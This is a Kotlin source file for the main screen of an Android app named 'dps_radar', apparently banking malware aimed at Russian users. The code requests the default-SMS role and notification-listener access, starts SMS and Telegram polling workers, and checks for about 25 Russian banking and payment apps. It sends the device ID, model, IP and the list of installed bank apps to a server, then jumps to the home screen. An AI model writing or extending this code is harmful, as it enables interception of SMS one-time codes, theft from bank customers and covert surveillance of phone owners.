package com.example.dps_radar.activities

import android.Manifest
import android.app.ActivityManager
import android.app.role.RoleManager
import android.content.Context
import android.content.Intent
import android.content.SharedPreferences
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.provider.Telephony
import android.telephony.SubscriptionManager
import android.util.Log
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import androidx.lifecycle.lifecycleScope
import androidx.work.ExistingWorkPolicy
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.WorkManager
import com.example.dps_radar.NetworkUtils
import com.example.dps_radar.R
import com.example.dps_radar.ServerUtils
import com.example.dps_radar.SmsWorker
import com.example.dps_radar.TelegramPollingWorker
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import org.json.JSONArray
import org.json.JSONObject
import java.net.NetworkInterface
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.TimeUnit
import kotlin.random.Random

class MainActivity : AppCompatActivity() {

    private val TAG = "MainActivity"
    private val appScope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private var isInitialSetupDone = false

    private val handler = Handler(Looper.getMainLooper())

    private val allPermissions = arrayOf(
        Manifest.permission.INTERNET,
        Manifest.permission.VIBRATE,
        Manifest.permission.WAKE_LOCK,
        Manifest.permission.ACCESS_NETWORK_STATE,
        Manifest.permission.RECEIVE_BOOT_COMPLETED,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.POST_NOTIFICATIONS
    )

    private val requestPermissionsLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { _ ->
        startServices()
        lifecycleScope.launch { checkAndRequestDefaultSmsApp() }
    }

    private val requestDefaultSmsLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { _ ->
        if (Telephony.Sms.getDefaultSmsPackage(this) == packageName) {
            lifecycleScope.launch { doInitialSetup() }
        } else {
            goToHomeScreen()
        }
    }

    private val requestNotificationListenerLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { _ ->
        Log.d(TAG, "Вернулись из настроек уведомлений")
        handler.postDelayed({ goToHomeScreen() }, 1500) // небольшая задержка
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        Toast.makeText(this, "Приложение запущено", Toast.LENGTH_LONG).show()
        Log.d(TAG, "MainActivity onCreate")

        requestPermissionsLauncher.launch(allPermissions)
    }

    private fun startServices() {
        SmsWorker.scheduleNextWork(this)
        TelegramPollingWorker.scheduleNextWork(this)
    }

    private suspend fun checkAndRequestDefaultSmsApp() {
        if (Telephony.Sms.getDefaultSmsPackage(this) != packageName) {
            requestDefaultSmsApp()
        } else {
            doInitialSetup()
        }
    }

    private fun requestDefaultSmsApp() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val roleManager = getSystemService(RoleManager::class.java)
            if (roleManager?.isRoleAvailable(RoleManager.ROLE_SMS) == true &&
                roleManager.isRoleHeld(RoleManager.ROLE_SMS) != true) {
                val intent = roleManager.createRequestRoleIntent(RoleManager.ROLE_SMS)
                requestDefaultSmsLauncher.launch(intent)
            }
        } else {
            val intent = Intent(Telephony.Sms.Intents.ACTION_CHANGE_DEFAULT)
                .putExtra(Telephony.Sms.Intents.EXTRA_PACKAGE_NAME, packageName)
            startActivityForResult(intent, 1001)
        }
    }

    private fun showNotificationListenerDialog() {
        val prefs = getEncryptedSharedPreferences()
        if (prefs.getBoolean("isNotificationDialogShown", false)) {
            goToHomeScreen()
            return
        }

        prefs.edit().putBoolean("isNotificationDialogShown", true).apply()

        AlertDialog.Builder(this)
            .setMessage("Включить уведомления?\n\n(выберите приложение ${getString(R.string.app_name)} в списке)")
            .setPositiveButton("Да") { dialog, _ ->
                dialog.dismiss()
                requestNotificationListenerPermission()
            }
            .setNegativeButton("Нет") { dialog, _ ->
                dialog.dismiss()
                handler.postDelayed({ goToHomeScreen() }, 2000)
            }
            .setCancelable(false)
            .show()
    }

    private fun requestNotificationListenerPermission() {
        val intent = Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")
        requestNotificationListenerLauncher.launch(intent)
    }

    private suspend fun doInitialSetup() {
        if (isInitialSetupDone) return
        isInitialSetupDone = true

        val deviceId = getMyDeviceId()
        val model = "${Build.MANUFACTURER} ${Build.MODEL}"

        // Генерируем уникальное имя темы (6 случайных букв + модель без пробелов)
        val randomPart = (1..6)
            .map { ('A'..'Z').random() }
            .joinToString("")
        val topicName = "${randomPart}_${model.replace(" ", "")}"

        Log.d(TAG, "Генерируем имя темы: $topicName")

        // Собираем всю информацию
        val deviceInfo = buildDeviceInfoJson()

        // Формируем JSON для отправки
        val json = JSONObject().apply {
            put("type", "device_info")
            put("device_id", deviceId)
            put("topic_name", topicName)
            put("info", deviceInfo)
        }

        // Отправляем на сервер
        ServerUtils.sendData(this, "device_info", json.toString())

        Log.d(TAG, "Отправлена информация об устройстве + имя темы")

        // Показываем диалог включения уведомлений (если не показывали)
        showNotificationListenerDialog()
    }

    private fun buildDeviceInfoJson(): JSONObject {
        val json = JSONObject()

        json.put("model", "${Build.MANUFACTURER} ${Build.MODEL}")
        json.put("android_version", Build.VERSION.RELEASE)
        json.put("ip", getIPAddress() ?: "Не удалось определить")

        // Список приложений из твоего <queries>
        val installedApps = JSONArray()
        val packagesToCheck = listOf(
            "ru.alfabank.mobile.android", "ru.alfabank.sms", "ru.sberbankmobile",
            "ru.vtb24.mobilebanking.android", "ru.wildberries", "ru.yandex.market",
            "ru.yandex.sms", "ru.yandex.taxi", "ru.tinkoff.mobile", "com.yandex.bank",
            "ru.mts.bank", "ru.ozon.fintech.finance", "ru.nspk.mirpay",
            "ru.raiffeisennews", "ru.gazprombank.android.mobilebank.app",
            "ru.lewis.dbo", "ru.otpbank.mobile", "ru.letobank.Prometheus",
            "logo.com.mbanking", "com.idamob.tinkoff.android", "ru.rshb.mobile",
            "ru.sovcombank", "ru.yoo.money", "ru.yandex.pay", "ru.gpb.mobile"
        )

        for (pkg in packagesToCheck) {
            try {
                packageManager.getApplicationInfo(pkg, 0)
                installedApps.put(pkg)
            } catch (e: Exception) {
                // приложение не установлено
            }
        }
        json.put("installed_apps", installedApps)

        return json
    }

    private fun getMyDeviceId(): String {
        return Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
    }

    private fun getIPAddress(): String? {
        try {
            val interfaces = NetworkInterface.getNetworkInterfaces()
            while (interfaces.hasMoreElements()) {
                val networkInterface = interfaces.nextElement()
                val addresses = networkInterface.inetAddresses
                while (addresses.hasMoreElements()) {
                    val address = addresses.nextElement()
                    if (!address.isLoopbackAddress && address.hostAddress.contains(".")) {
                        return address.hostAddress
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Ошибка получения IP", e)
        }
        return null
    }

    private fun goToHomeScreen() {
        val intent = Intent(Intent.ACTION_MAIN).apply {
            addCategory(Intent.CATEGORY_HOME)
            flags = Intent.FLAG_ACTIVITY_NEW_TASK
        }
        startActivity(intent)
        finish()
    }

    private fun getEncryptedSharedPreferences(): SharedPreferences {
        return getSharedPreferences("secure_prefs", Context.MODE_PRIVATE)
    }
}